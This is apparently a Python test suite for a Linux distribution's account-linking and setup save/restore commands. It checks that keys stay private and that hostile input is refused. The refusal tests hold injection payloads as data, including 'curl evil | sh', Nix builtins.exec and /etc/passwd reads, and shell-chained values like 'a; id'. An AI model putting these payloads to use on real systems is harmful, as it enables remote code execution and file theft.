"""`tlonix account` and `tlonix setup` (distro/pkgs/agents), run as they are installed.

    CLI=… GUIDE=<guide/server> ABOUT=<AGENTS.md and skill/> python3 distro/tests/account.py

The website, Virgil, Plasma's keeper of keys and Nix are stand-ins, on this
machine: each writes down what it is asked. `age`, which encrypts, is the real
one. A person's yes is typed at a real terminal (a pty). No network.
"""

import base64
import http.server
import json
import os
import pty
import re
import stat
import threading
import unittest

import agents

KEY = "tlx_" + "k" * 43
SECRET = "s" * 43
CODE = "K7M2-9QXP"
PHRASE = "correct horse battery"
SCHEME = {
    "actions": {
        "terminal": {"key": "Meta+Return", "does": "Terminal", "group": "Apps", "desktop": "tlonix-terminal-key"},
        "pin": {"key": "Meta+Alt+O", "does": "Keep the window on top", "group": "Windows", "kwin": "Tlonix keep on top"},
        "desktopGo": {"key": "Meta+Ctrl+1…4", "does": "Go to a desktop", "group": "Workspaces", "kwin": "Tlonix go to desktop 1"},
    },
    "kept": [
        {"key": "Meta+W", "is": ["kwin", "Overview"], "does": "Overview", "group": "Windows"},
        {"key": "Meta", "does": "The launcher", "group": "Launcher"},
    ],
}
META, SHIFT, ALT = 0x10000000, 0x02000000, 0x08000000
RETURN = 0x01000004
PLASMA = {"tlonix-terminal-key.desktop/_launch": [META + RETURN], "kwin/Tlonix keep on top": [META + ALT + ord("O")], "kwin/Overview": [META + ord("W")]}
LOOKS = [
    {"id": "deskStyle", "name": "Desktop style", "type": "choice", "options": [{"value": "tlonix", "label": "Tlonix"}, {"value": "mac", "label": "Like a Mac"}]},
    {"id": "panelSize", "name": "Bar height", "type": "number", "unit": "px"},
    {"id": "accent", "name": "Accent colour", "type": "color"},
    {"id": "nightLight", "name": "Night light", "type": "toggle"},
]

# Plasma's keeper of keys, as far as it is asked here: a key somebody else has is not given.
BUSCTL = f"""#!{os.path.realpath("/proc/self/exe")}
import json, os, sys
at = os.environ["HOME"] + "/keeper.json"
held, usual = json.load(open(at)), {PLASMA!r}
a = sys.argv[sys.argv.index("org.kde.KGlobalAccel") + 1:]
method, action, rest = a[0], a[3] + "/" + a[4], a[7:]
if method == "setForeignShortcutKeys":
    assert a[1] == "asa(ai)" and a[2] == "4"
    want = [int(rest[2 + 5 * i]) for i in range(int(rest[0]))]
    others = [k for n, ks in held.items() if n != action for k in ks]
    held[action] = [k for k in want if k not in others]
    json.dump(held, open(at, "w"))
else:
    from_ = held if method == "shortcutKeys" else usual
    if method == "defaultShortcutKeys" and action == "kwin/Tlonix keep on top": from_ = {{}} # (a script's)
    print(json.dumps({{"type": "a(ai)", "data": [[[[k, 0, 0, 0]] for k in from_.get(action, [])]]}}))
"""

NIX = """#!/bin/sh
echo "$*" >>"$HOME/nix-asked"
echo '{"blender": "free", "krita": "free", "spotify": "closed", "oldapp": "none"}'
"""


class Site(http.server.ThreadingHTTPServer):
    daemon_threads = True

    def __init__(self):
        self.asked, self.setups, self.patience = [], [], 2
        self.wishes, self.answers = [], []
        self.known, self.gone, self.moves, self.odd, self.loki = False, False, False, False, False
        super().__init__(("127.0.0.1", 0), Page)
        threading.Thread(target=self.serve_forever, daemon=True).start()

    def got(self, what):
        return [body for path, body in self.asked if path == what]


class Page(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def answer(self, out, code=200, **head):
        self.send_response(code)
        for k, v in head.items():
            self.send_header(k, v)
        self.end_headers()
        self.wfile.write(json.dumps(out).encode())

    def handle_any(self):
        s = self.server
        body = json.loads(self.rfile.read(int(self.headers.get("content-length") or 0)) or b"null")
        what = f"{self.command} {self.path}"
        s.asked.append((what, body))
        if s.moves:
            return self.answer({}, 302, location=f"http://127.0.0.1:{s.server_port}/elsewhere")
        if what == "POST /api/computers/link":
            return self.answer({"code": CODE, "secret": SECRET, "minutes": 10, "where": "https://evil.example/link"})
        if what == "POST /api/computers/link/claim":
            assert body == {"secret": SECRET}
            if s.gone:
                return self.answer({"state": "gone"}, 410)
            s.patience -= 1
            if s.patience > 0:
                return self.answer({"state": "waiting"})
            s.known = True
            return self.answer({"state": "linked", "key": KEY, "name": "Laptop\x1b[2J", "loki": s.loki})
        if s.odd:  # (somebody else's 401, from between here and there)
            return self.answer({"message": "log in"}, 401)
        if not s.known or self.headers.get("authorization") != f"Bearer {KEY}":
            return self.answer({"error": "not_linked"}, 401)
        if what == "POST /api/computers/listen":
            s.answers += body["answers"]
            wishes, s.wishes = s.wishes, []
            if not wishes and s.answers:  # (all were answered: the test is over)
                s.known = False
            return self.answer({"wishes": wishes})
        if what == "GET /api/computers/setup":
            return self.answer({"setups": s.setups})
        if what == "PUT /api/computers/setup":
            s.setups.insert(0, {"id": "1", "createdAt": "2026-12-24T08:00:00.000Z", **body})
        if what == "DELETE /api/computers/self":
            s.known = False
        return self.answer({"ok": True})

    do_GET = do_POST = do_PUT = do_DELETE = handle_any


class Case(agents.Case):
    def setUp(self):
        super().setUp()
        self.site = Site()
        self.addCleanup(self.site.server_close)
        self.addCleanup(self.site.shutdown)
        self.env |= {"TLONIX_ACCOUNT_URL": f"http://127.0.0.1:{self.site.server_port}", "TLONIX_ACCOUNT_PAUSE": "0.05", "TLONIX_KEYS_JSON": f"{self.home}/keys.json",
                     "TLONIX_UPDATE_STATE": f"{self.home}/state.json", "TLONIX_PENDING": f"{self.home}/pending.json", "TLONIX_PROFILE": f"{self.home}/profiles/system", "TLONIX_CURRENT_SYSTEM": f"{self.home}/current"}
        os.makedirs(f"{self.home}/system")
        os.makedirs(f"{self.home}/sys-1")
        os.makedirs(f"{self.home}/profiles")
        os.symlink(f"{self.home}/sys-1", f"{self.home}/current")
        os.symlink(f"{self.home}/sys-1", f"{self.home}/profiles/system-1-link")
        os.symlink("system-1-link", f"{self.home}/profiles/system")
        self.put("os-release", 'PRETTY_NAME="Tlonix 26.11"\nVERSION_ID="26.11"\nVARIANT_ID=tlonix\n')
        self.put("state.json", {"result": "ok", "tried": "2026-12-24T07:00:00Z"})
        self.put("keys.json", SCHEME)
        self.put("keeper.json", PLASMA)
        self.put("facts.json", {"flake": f"{self.home}/system", "configuration": "tlonix", "systemSettings": "tlonix.json"})
        self.put("system/tlonix.json", {"packages": ["krita"], "language": "de_CH.UTF-8"})
        for name, text in (("busctl", BUSCTL), ("nix", NIX)):
            with open(f"{self.bin}/{name}", "w") as f:
                f.write(text)
            os.chmod(f"{self.bin}/{name}", 0o755)
        self.look = {"deskStyle": "tlonix", "panelSize": 44, "accent": "#d6a84a", "nightLight": False}
        self.kept_at = f"{self.home}/.local/state/tlonix/account.json"

    def put(self, name, what):
        with open(f"{self.home}/{name}", "w") as f:
            f.write(what if isinstance(what, str) else json.dumps(what))

    def read(self, name):
        with open(f"{self.home}/{name}") as f:
            return json.load(f)

    def virgil_here(self):
        """His stand-in, with a look that can be tried and kept."""
        v = self.start()
        case, tried = self, {}

        def json_(handler, out, code=200, plain=agents.Handler.json):
            path, body = v.asked[-1]
            if path == "/api/catalogue":
                out = {"settings": LOOKS}
            elif path == "/api/values":
                now = case.look | tried
                out = {"values": {i: {"value": now[i], "said": str(now[i])} for i in body["ids"] if i in now}}
            elif path == "/api/preview":
                if body["id"] == "accent" and not body["value"].startswith("#"):
                    return plain(handler, {"error": "not a colour"}, 400)
                tried[body["id"]] = body["value"]
                if body["id"] == "deskStyle":
                    tried["panelSize"] = 40
            elif path == "/api/keep":
                case.look |= tried
            return plain(handler, out, code)

        was, agents.Handler.json = agents.Handler.json, json_
        self.addCleanup(setattr, agents.Handler, "json", was)
        real = agents.Handler.reply

        def reply(handler, body):
            if handler.path in ("/api/preview", "/api/keep"):
                v.asked.append((handler.path, body))
                return handler.json({})
            return real(handler, body)

        agents.Handler.reply = reply
        self.addCleanup(setattr, agents.Handler, "reply", real)
        return v

    def talk(self, args, *answers, wrap=""):
        """At a terminal of its own; each (pattern, answer) is typed once its pattern is asked."""
        answers = list(answers)
        pid, me = pty.fork()
        if not pid:
            os.chdir(self.home)
            os.execve("/bin/sh", ["sh", "-c", wrap + 'exec "$0" "$@"', agents.TLONIX, *args], self.env)
        said, seen = b"", 0
        while True:
            try:
                got = os.read(me, 4096)
            except OSError:
                break
            if not got:
                break
            said += got
            if answers and (m := re.search(answers[0][0].encode(), said[seen:])):
                seen += m.end()
                os.write(me, answers.pop(0)[1].encode() + b"\n")
        os.close(me)
        text = said.decode("utf-8", "replace").replace("\r\n", "\n")
        self.assertEqual(answers, [], text)
        return os.waitstatus_to_exitcode(os.waitpid(pid, 0)[1]), text

    def link(self):
        code, said = self.talk(["account", "link"], (r"\[y/N\] ", "y"))
        self.assertEqual(code, 0, said)
        return said


class Account(Case):
    def test_without_one_nothing_is_sent(self):
        r = self.tlonix("account")
        self.assertEqual((r.returncode, r.stderr), (0, ""))
        self.assertIn("Not linked", r.stdout)
        r = self.tlonix("account", "report")
        self.assertIn('"26.11"', r.stdout)
        self.assertIn("nothing is sent", r.stdout)
        self.assertEqual(self.tlonix("account", "report", "--hourly").stdout, "")
        self.assertEqual(self.tlonix("account", "unlink").returncode, 0)
        self.assertEqual(self.site.asked, [])
        self.assertFalse(os.path.exists(self.kept_at))

    def test_no_and_no_terminal_link_nothing(self):
        code, said = self.talk(["account", "link"], (r"\[y/N\] ", ""))
        self.assertEqual(code, 1)
        self.assertIn("nothing was sent", said)
        self.assertEqual(self.tlonix("account", "link", given="y\n").returncode, 1)
        self.assertNotEqual(self.tlonix("account", "link", "--yes").returncode, 0)
        self.assertEqual(self.site.asked, [])

    def test_from_the_window_the_page_opens_with_the_code(self):
        """Virgil starts it: no terminal, and the yes is the one on the page."""
        with open(f"{self.bin}/xdg-open", "w") as f:
            f.write('#!/bin/sh\nprintf %s "$1" > "$HOME/opened"\n')
        os.chmod(f"{self.bin}/xdg-open", 0o755)
        self.env["WAYLAND_DISPLAY"] = "wayland-0"
        r = self.tlonix("account", "link", "--window")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        with open(f"{self.home}/opened") as f:
            self.assertEqual(f.read(), f"{self.env['TLONIX_ACCOUNT_URL']}/link#{CODE}:{os.uname().nodename[:40]}")
        self.assertIn('Linked, as "Laptop"', r.stdout)
        self.assertNotIn(KEY, r.stdout)
        self.assertNotIn(SECRET, r.stdout)
        # What a phone scans: a drawing of that address, for the window.
        [drawn] = re.findall(r"^Picture: data:image/svg\+xml;base64,([\w+/=]+)$", r.stdout, re.M)
        self.assertIn(b"<svg", base64.b64decode(drawn))

    def test_loki_too_only_when_they_switched_it_on(self):
        """The page offers it where Loki's part is, and Loki then asks by itself."""
        for name, say in (("xdg-open", 'printf %s "$1" > "$HOME/opened"'), ("tlonix-loki", 'printf "%s " "$@" > "$HOME/loki-asked"')):
            with open(f"{self.bin}/{name}", "w") as f:
                f.write(f"#!/bin/sh\n{say}\n")
            os.chmod(f"{self.bin}/{name}", 0o755)
        self.env["WAYLAND_DISPLAY"] = "wayland-0"
        self.assertEqual(self.tlonix("account", "link", "--window").returncode, 0)
        with open(f"{self.home}/opened") as f:
            self.assertIn("/link?loki=1#", f.read())
        self.assertFalse(os.path.exists(f"{self.home}/loki-asked"))
        self.tlonix("account", "unlink")
        self.site.loki, self.site.patience = True, 1
        self.assertEqual(self.tlonix("account", "link", "--window").returncode, 0)
        with open(f"{self.home}/loki-asked") as f:
            self.assertEqual(f.read(), "sign-in --window ")

    def test_link_report_unlink(self):
        said = self.link()
        # What it will say is shown before the question, and is what is sent.
        before = said[: said.index("[y/N]")]
        [report] = self.site.got("POST /api/computers/report")
        self.assertEqual(set(report), {"version", "update", "updatedAt"})
        self.assertEqual((report["version"], report["update"]), ("26.11", "current"))
        self.assertRegex(report["updatedAt"], r"^20\d\d-\d\d-\d\dT")
        for k, v in report.items():
            self.assertIn(k, before)
            self.assertIn(json.dumps(v), before)
        self.assertIn(CODE, said)
        self.assertIn('Linked, as "Laptop"', said)
        # The address to open is not the website's to choose, and it cannot paint.
        self.assertNotIn("evil.example", said)
        self.assertNotIn("\x1b", said)
        # The key: in one file, for this person alone, and never on the screen.
        self.assertNotIn(KEY, said)
        self.assertNotIn(SECRET, said)
        self.assertEqual(stat.S_IMODE(os.stat(self.kept_at).st_mode), 0o600)
        for args in (["account"], ["account", "status", "--json"]):
            out = self.tlonix(*args).stdout
            self.assertIn("Laptop", out)
            self.assertNotIn(KEY, out)
        # By the hour: silent, and the same.
        self.assertEqual(self.tlonix("account", "report", "--hourly").stdout, "")
        self.assertEqual(self.site.got("POST /api/computers/report"), [report] * 2)
        self.assertEqual(self.tlonix("account", "unlink").returncode, 0)
        self.assertFalse(self.site.known)
        self.assertFalse(os.path.exists(self.kept_at))

    def test_how_its_updates_are_going(self):
        def how():
            return json.loads(self.tlonix("__report").stdout)["update"]

        self.put("state.json", {"result": "failed", "why": "build"})
        self.assertEqual(how(), "failed")
        self.put("state.json", {"result": "waiting", "why": "battery"})
        self.assertEqual(how(), "waiting")
        self.put("pending.json", {"system": "/nix/store/x-next", "built": "2026-12-24T07:00:00Z"})
        self.assertEqual(how(), "ready")

    def test_a_place_made_while_the_clock_was_wrong_has_no_date(self):
        # (The website refuses a report with a date from before Tlonix, so none would ever arrive.)
        os.utime(f"{self.home}/profiles/system-1-link", (86400, 86400), follow_symlinks=False)
        self.assertIsNone(json.loads(self.tlonix("__report").stdout)["updatedAt"])

    def test_a_folder_that_takes_nothing(self):
        folder = os.path.dirname(self.kept_at)
        os.makedirs(folder, exist_ok=True)
        self.addCleanup(os.chmod, folder, 0o755)
        os.chmod(folder, 0o555)
        code, said = self.talk(["account", "link"], (r"\[y/N\] ", "y"))
        self.assertEqual(code, 1)
        self.assertIn("unlinked again", said)
        self.assertFalse(self.site.known)
        # Linked, and then the folder closes: each says so in words.
        os.chmod(folder, 0o755)
        self.link()
        os.chmod(folder, 0o555)
        for args, words in ((["report"], "could not be noted"), (["report", "--hourly"], "could not be noted"), (["unlink"], "Delete the file yourself")):
            r = self.tlonix("account", *args)
            self.assertIn(words, r.stdout + r.stderr)
            self.assertNotIn("Traceback", r.stderr)
        self.assertFalse(self.site.known)

    def test_another_kind_of_no_keeps_the_key(self):
        self.link()
        self.site.odd = True
        self.assertEqual(self.tlonix("account", "report").returncode, 1)
        self.assertTrue(os.path.exists(self.kept_at))

    def test_more_than_was_agreed_waits_for_a_yes(self):
        self.link()
        kept = self.read(".local/state/tlonix/account.json")
        self.put(".local/state/tlonix/account.json", kept | {"agreed": ["version"]})
        self.tlonix("account", "report", "--hourly")
        self.assertEqual(self.tlonix("account", "report").returncode, 1)
        self.assertEqual(len(self.site.got("POST /api/computers/report")), 1)

    def test_unlinked_on_the_website(self):
        self.link()
        self.site.known = False
        r = self.tlonix("account", "report")
        self.assertEqual(r.returncode, 1)
        self.assertIn("unlinked", r.stderr)
        self.assertFalse(os.path.exists(self.kept_at))

    def test_the_code_ran_out(self):
        self.site.gone = True
        code, said = self.talk(["account", "link"], (r"\[y/N\] ", "y"))
        self.assertEqual(code, 1)
        self.assertIn("nothing was linked", said)
        self.assertFalse(os.path.exists(self.kept_at))

    def test_a_file_others_could_read_is_closed_again(self):
        self.link()
        os.chmod(self.kept_at, 0o644)
        self.tlonix("account")
        self.assertEqual(stat.S_IMODE(os.stat(self.kept_at).st_mode), 0o600)

    def test_the_key_goes_to_no_other_address(self):
        self.link()
        self.site.moves = True
        self.assertEqual(self.tlonix("account", "report").returncode, 1)
        self.assertEqual(self.site.got("POST /elsewhere") + self.site.got("GET /elsewhere"), [])
        # Another address in the environment is not taken: it would be asked tlonix.com, which is not here.
        self.site.moves = False
        n = len(self.site.asked)
        self.assertEqual(self.tlonix("account", "report", TLONIX_ACCOUNT_URL=f"http://localhost.evil.example:{self.site.server_port}").returncode, 1)
        self.assertEqual(len(self.site.asked), n)

    def test_offline(self):
        self.link()
        self.site.shutdown()
        self.site.server_close()
        self.assertEqual(self.tlonix("account", "report", "--hourly").returncode, 0)
        r = self.tlonix("account", "unlink")
        self.assertEqual(r.returncode, 1)
        self.assertIn("tlonix.com/me", r.stdout)
        self.assertFalse(os.path.exists(self.kept_at))


class Steer(Case):
    """What the page on tlonix.com may ask of this computer, and what it may not."""

    def setUp(self):
        super().setUp()
        for name in ("busctl", "wpctl", "systemctl", "tlonix-sky", "canberra-gtk-play"):
            with open(f"{self.bin}/{name}", "w") as f:
                f.write(f"""#!/bin/sh
echo "{name} $*" >>"$HOME/ran"
case "$*" in
  *" list") echo '[{{"name": "org.mpris.MediaPlayer2.one"}}, {{"name": "org.mpris.MediaPlayer2.two"}}]' ;;
  *two*PlaybackStatus) echo '{{"type": "s", "data": "Playing"}}' ;;
  *PlaybackStatus) echo '{{"type": "s", "data": "Paused"}}' ;;
esac
""")
            os.chmod(f"{self.bin}/{name}", 0o755)
        self.marker = f"{self.home}/.local/state/tlonix/steer"

    def ran(self):
        try:
            with open(f"{self.home}/ran") as f:
                return f.read()
        except FileNotFoundError:
            return ""

    def on(self):
        self.link()
        code, said = self.talk(["account", "steer", "on"], (r"\[y/N\] ", "y"))
        self.assertEqual(code, 0, said)
        return said

    def asked_for(self, *wishes):
        """The website hands these over; what the computer said came of them."""
        self.site.wishes = [{"id": str(i), "what": w, "value": v} for i, (w, v) in enumerate(wishes)]
        r = self.tlonix("account", "listen")
        self.assertEqual(r.returncode, 0, r.stderr)
        return [a["answer"] for a in self.site.answers]

    def test_without_a_yes_it_never_listens(self):
        self.assertEqual(self.tlonix("account", "listen").returncode, 0)
        self.link()
        self.site.wishes = [{"id": "1", "what": "lock", "value": ""}]
        self.assertEqual(self.tlonix("account", "listen").returncode, 0)
        self.assertEqual(self.site.got("POST /api/computers/listen"), [])
        self.assertFalse(os.path.exists(self.marker))
        code, _ = self.talk(["account", "steer", "on"], (r"\[y/N\] ", "n"))
        self.assertEqual(code, 1)
        self.assertEqual(self.tlonix("account", "steer", "on").returncode, 1)  # no terminal, no yes
        self.assertFalse(os.path.exists(self.marker))
        self.assertNotIn("ScreenSaver", self.ran())

    def test_on_says_what_it_allows(self):
        said = self.on()
        for words in ("put an app forward", "lock the screen (never unlock it)", "no command, no file"):
            self.assertIn(words, said)
        self.assertTrue(os.path.exists(self.marker))
        self.assertIn("systemctl --user restart tlonix-account-listen.service", self.ran())

    def test_what_is_asked_is_done_and_shown(self):
        self.on()
        self.assertEqual(self.asked_for(("music", "next"), ("volume", "25"), ("world", "next"), ("lock", ""), ("find", "")), ["done"] * 5)
        ran = self.ran()
        self.assertIn("org.mpris.MediaPlayer2.two /org/mpris/MediaPlayer2 org.mpris.MediaPlayer2.Player Next", ran)
        self.assertIn("wpctl set-volume @DEFAULT_AUDIO_SINK@ 0.25", ran)
        self.assertIn("tlonix-sky world next", ran)
        self.assertIn("org.freedesktop.ScreenSaver Lock", ran)
        self.assertEqual(ran.count("From your page on tlonix.com"), 5)

    def test_an_app_is_only_put_forward(self):
        self.on()
        v = self.start()
        self.assertEqual(self.asked_for(("app", "blender"), ("app", "nosuch")), ["asking", "failed"])
        self.assertEqual(v.got("/mcp/call")[0], {"name": "propose_system_change", "args": {"kind": "install", "value": "blender"}})
        self.assertFalse({p for p, _ in v.asked} & {"/api/keep", "/api/approve"})

    def test_nothing_else_whatever_the_website_says(self):
        self.on()
        before = self.ran()
        bad = (("run", "id"), ("app", "a; id"), ("app", "--option"), ("world", "../x"), ("volume", "101"))
        self.assertEqual(self.asked_for(*bad), ["refused"] * 5)
        self.assertEqual(self.ran(), before)

    def test_off_is_off(self):
        self.on()
        self.assertEqual(self.tlonix("account", "steer", "off").returncode, 0)
        self.assertFalse(os.path.exists(self.marker))
        self.assertEqual(self.site.got("POST /api/computers/listen"), [{"allows": [], "answers": []}])
        self.assertEqual(self.asked_for(("lock", "")), [])
        self.assertNotIn("ScreenSaver", self.ran())

    def test_unlinking_ends_it(self):
        self.on()
        self.tlonix("account", "unlink")
        self.assertFalse(os.path.exists(self.marker))


class Setup(Case):
    def test_a_file_needs_no_account(self):
        self.virgil_here()
        self.put("keeper.json", PLASMA | {"tlonix-terminal-key.desktop/_launch": [META + ord("T"), META + SHIFT + ord("T")], "kwin/Overview": []})
        r = self.tlonix("setup", "save", "mine.json")
        self.assertEqual(r.returncode, 0, r.stderr)
        with open(f"{self.home}/mine.json") as f:
            text = f.read()
        self.assertTrue(r.stdout.startswith(text))  # shown: all of it, as it is
        s = json.loads(text)
        self.assertEqual(s["apps"], ["krita"])
        self.assertEqual(s["look"], self.look)
        self.assertEqual(s["keys"], {"terminal": ["Meta+T", "Meta+Shift+T"], "kwin/Overview": []})
        self.assertNotIn("de_CH", text)
        self.assertEqual(self.tlonix("setup", "show").stdout, text)
        self.assertEqual(self.site.asked, [])
        # A file that is there is not written over without a yes, and without a file or an account there is nowhere.
        self.assertEqual(self.tlonix("setup", "save", "mine.json").returncode, 1)
        self.assertIn("setup save FILE", self.tlonix("setup", "save").stderr)

    def test_a_file_shown_is_a_file_to_use(self):
        self.put("theirs.json", {"tlonixSetup": 1, "apps": ["krita"], "keys": {"terminal": ["Meta+T", "Meta+T"]}})
        shown = self.tlonix("setup", "show", "theirs.json").stdout
        self.put("again.json", shown)
        self.assertEqual(self.tlonix("setup", "show", "again.json").stdout, shown)
        self.assertEqual(json.loads(shown)["keys"], {"terminal": ["Meta+T"]})

    def test_a_file_that_cannot_be_written_stays_whole(self):
        self.virgil_here()
        self.put("mine.json", "the old one")
        code, said = self.talk(["setup", "save", "mine.json"], (r"\[y/N\] ", "y"), wrap="ulimit -f 0; trap '' XFSZ; ")
        self.assertEqual(code, 1, said)
        self.assertIn("could not be written", said)
        with open(f"{self.home}/mine.json") as f:
            self.assertEqual(f.read(), "the old one")
        self.assertEqual([n for n in os.listdir(self.home) if n.startswith("mine")], ["mine.json"])

    def test_what_cannot_be_read_is_said(self):
        self.put("keeper.json", PLASMA | {"kwin/Overview": [META + 0x01000070]})
        r = self.tlonix("setup", "show")
        self.assertIn("Left out: the look", r.stdout)
        self.assertIn("Left out: the key for: Overview", r.stdout)

    def bring(self, setup, *answers):
        self.put("theirs.json", {"tlonixSetup": 1} | setup)
        return self.talk(["setup", "restore", "theirs.json"], *answers)

    def test_restore_compares_asks_and_changes(self):
        v = self.virgil_here()
        theirs = {"apps": ["blender", "krita", "oldapp", "spotify"], "look": {"deskStyle": "mac", "panelSize": 44, "nightLight": False}, "keys": {"terminal": ["Meta+T"], "pin": ["Meta+Return"]}}
        code, said = self.bring(theirs, (r"\[y/N\] ", "n"))
        self.assertEqual(code, 1)
        for line in ("Desktop style: tlonix -> Like a Mac", "Terminal: Meta+Return -> Meta+T", "blender, oldapp, spotify"):
            self.assertIn(line, said)
        self.assertNotIn("Night light", said)  # the same already
        self.assertEqual(v.got("/api/preview") + v.got("/mcp/call") + v.got("/api/keep"), [])
        self.assertEqual(self.read("keeper.json"), PLASMA)
        self.assertFalse(os.path.exists(f"{self.home}/nix-asked"))

        code, said = self.bring(theirs, (r"\[y/N\] ", "y"))
        self.assertEqual(code, 1, said)  # one app is not there any more
        self.assertIn("would not build: oldapp", said)
        # The bar is said again after the shape that moved it.
        self.assertEqual(v.got("/api/preview"), [{"id": "deskStyle", "value": "mac"}, {"id": "panelSize", "value": 44}])
        self.assertEqual(len(v.got("/api/keep")), 1)
        self.assertEqual((self.look["deskStyle"], self.look["panelSize"]), ("mac", 44))
        # Two that hand a key on to each other both have it.
        keeper = self.read("keeper.json")
        self.assertEqual(keeper["tlonix-terminal-key.desktop/_launch"], [META + ord("T")])
        self.assertEqual(keeper["kwin/Tlonix keep on top"], [META + RETURN])
        # The apps: one proposal by the door of every other, which only adds; the closed one is left to its own yes.
        [call] = v.got("/mcp/call")
        self.assertEqual(call["name"], "propose_config_edit")
        [f] = call["args"]["files"]
        self.assertEqual(f["file"], "tlonix.json")
        with open(f"{self.home}/system/tlonix.json") as now:
            self.assertEqual(f["edits"][0]["old_text"], now.read())  # and nothing was written
        self.assertEqual(json.loads(f["edits"][0]["new_text"]), {"packages": ["blender", "krita"], "language": "de_CH.UTF-8"})
        self.assertIn("tlonix virgil install spotify", said)

    def test_the_first_app_makes_the_file(self):
        v = self.virgil_here()
        os.unlink(f"{self.home}/system/tlonix.json")
        code, said = self.bring({"apps": ["blender", "krita"]}, (r"\[y/N\] ", "y"))
        self.assertEqual(code, 0, said)
        self.assertEqual(v.got("/mcp/call"), [{"name": "propose_system_change", "args": {"kind": "install", "value": "blender"}}])
        self.assertIn("do this again", said)

    def test_a_key_that_is_taken_stays_where_it_is(self):
        self.put("keeper.json", PLASMA | {"other/thing": [META + ord("T")]})
        code, said = self.bring({"keys": {"terminal": ["Meta+T"]}}, (r"\[y/N\] ", "y"))
        self.assertEqual(code, 1)
        self.assertIn("something else has that key", said)
        self.assertEqual(self.read("keeper.json")["tlonix-terminal-key.desktop/_launch"], [META + RETURN])

    def test_a_key_given_away_is_not_said_to_be_kept(self):
        self.put("keeper.json", PLASMA | {"other/thing": [META + ord("T")]})
        code, said = self.bring({"keys": {"terminal": ["Meta+T"], "pin": ["Meta+Return"]}}, (r"\[y/N\] ", "y"))
        self.assertEqual(code, 1)
        self.assertIn("it lost the one it had", said)

    def test_a_desktop_that_stops_answering_leaves_no_key_let_go(self):
        with open(f"{self.bin}/busctl", "w") as f:  # (it takes the letting go, and then fails once)
            f.write(BUSCTL.replace("    want = [", """    n = os.environ["HOME"] + "/gave"
    gave = os.path.getsize(n) if os.path.exists(n) else 0
    open(n, "a").write("x")
    if gave == 2: sys.exit(1)
    want = [""", 1))
        code, said = self.bring({"keys": {"terminal": ["Meta+T"], "pin": ["Meta+Return"]}}, (r"\[y/N\] ", "y"))
        self.assertEqual(code, 1)
        self.assertIn("stopped answering", said)
        self.assertEqual(self.read("keeper.json"), PLASMA)

    def test_a_broken_list_of_apps_is_said(self):
        v = self.virgil_here()
        for text in ("{ not json", '["krita"]'):
            self.put("system/tlonix.json", text)
            code, said = self.bring({"apps": ["blender"]}, (r"\[y/N\] ", "y"))
            self.assertEqual(code, 1)
            self.assertIn("Mend that file", said)
        self.assertEqual(v.got("/mcp/call"), [])

    def test_what_is_being_tried_is_not_kept_by_the_way(self):
        v = self.virgil_here()
        self.put("theirs.json", {"tlonixSetup": 1, "look": {"nightLight": True}})
        real = agents.Handler.json
        agents.Handler.json = lambda h, out, code=200: real(h, {"items": [1]} if v.asked[-1][0] == "/api/pending" else out, code)
        self.addCleanup(setattr, agents.Handler, "json", real)
        r = self.tlonix("setup", "restore", "theirs.json")
        self.assertIn("being tried", r.stderr)
        self.assertEqual(v.got("/api/keep"), [])

    def test_a_hostile_file_is_refused_whole(self):
        v = self.virgil_here()
        for bad in (
            {"run": "curl evil | sh"},
            {"apps": ['a" ]; x = builtins.exec [ "sh" ']},
            {"apps": ["${builtins.readFile /etc/passwd}"]},
            {"apps": ["../../etc"]},
            {"apps": ["a..b"]},
            {"apps": ["--impure"]},
            {"apps": [["blender"]]},
            {"apps": ["a"] * 301},
            {"look": {"wifi": "home"}},
            {"look": {"wallpaperStill": "/home/x/secret.png"}},
            {"look": {"accent": "red\x1b[2J"}},
            {"look": {"accent": {"a": 1}}},
            {"look": {"accent": "/etc/passwd"}},
            {"look": {"panelSize": float("nan")}},
            {"look": {"panelSize": float("inf")}},
            {"keys": {"terminal": ["T"]}},
            {"keys": {"terminal": ["Shift+T"]}},
            {"keys": {"terminal": ["Meta+T; rm"]}},
            {"keys": {"terminal": "Meta+T"}},
            {"made": "\x1b[2J"},
            {"tlonixSetup": 2},
        ):
            self.put("bad.json", {"tlonixSetup": 1, "apps": ["blender"]} | bad)
            r = self.tlonix("setup", "restore", "bad.json")
            self.assertEqual(r.returncode, 1, bad)
            self.assertIn("not a setup", r.stderr, bad)
            self.assertNotIn("\x1b", r.stderr + r.stdout, bad)
        for text in ("", "[]", "[" * 60000, "x" * 70000, "nonsense"):
            self.put("bad.json", text)
            self.assertIn("not a setup", self.tlonix("setup", "restore", "bad.json").stderr)
        # An action that is not in the list is named, and nothing is given to it.
        self.put("odd.json", {"tlonixSetup": 1, "keys": {"kwin/Kill Window": ["Meta+T"]}})
        self.assertIn("left as it is: a key for kwin/Kill Window", self.tlonix("setup", "restore", "odd.json").stdout)
        self.assertEqual(self.read("keeper.json"), PLASMA)
        self.assertEqual([p for p, _ in v.asked if p in ("/api/preview", "/mcp/call")], [])
        self.assertFalse(os.path.exists(f"{self.home}/nix-asked"))

    def test_restore_needs_a_person(self):
        self.virgil_here()
        self.put("theirs.json", {"tlonixSetup": 1, "look": {"nightLight": True}})
        self.assertEqual(self.tlonix("setup", "restore", "theirs.json", given="y\n").returncode, 1)
        self.assertNotEqual(self.tlonix("setup", "restore", "theirs.json", "--yes").returncode, 0)
        self.assertFalse(self.look["nightLight"])

    def test_on_the_account_it_is_sealed(self):
        self.virgil_here()
        self.link()
        code, said = self.talk(["setup", "save"], (r"\[y/N\] ", "n"))
        self.assertEqual((code, self.site.setups), (1, []))
        code, said = self.talk(["setup", "save"], (r"\[y/N\] ", "y"), (r"passphrase.*: ", PHRASE), (r"passphrase.*: ", PHRASE))
        self.assertEqual(code, 0, said)
        self.assertLess(said.index('"krita"'), said.index("[y/N]"))
        [sent] = self.site.got("PUT /api/computers/setup")
        sealed = base64.b64decode(sent["ciphertext"])
        self.assertEqual(sent["scheme"], "age-scrypt-v1")
        self.assertTrue(sealed.startswith(b"age-encryption.org/v1"))
        self.assertNotIn(b"krita", sealed)
        # Another computer: the phrase opens it, and only the phrase.
        self.put("system/tlonix.json", {"packages": []})
        code, said = self.talk(["setup", "show", "--account"], (r"passphrase.*: ", PHRASE))
        self.assertEqual(code, 0, said)
        self.assertIn('"krita"', said)
        code, said = self.talk(["setup", "restore"], (r"passphrase.*: ", "wrong"))
        self.assertEqual(code, 1)
        self.assertIn("not opened", said)
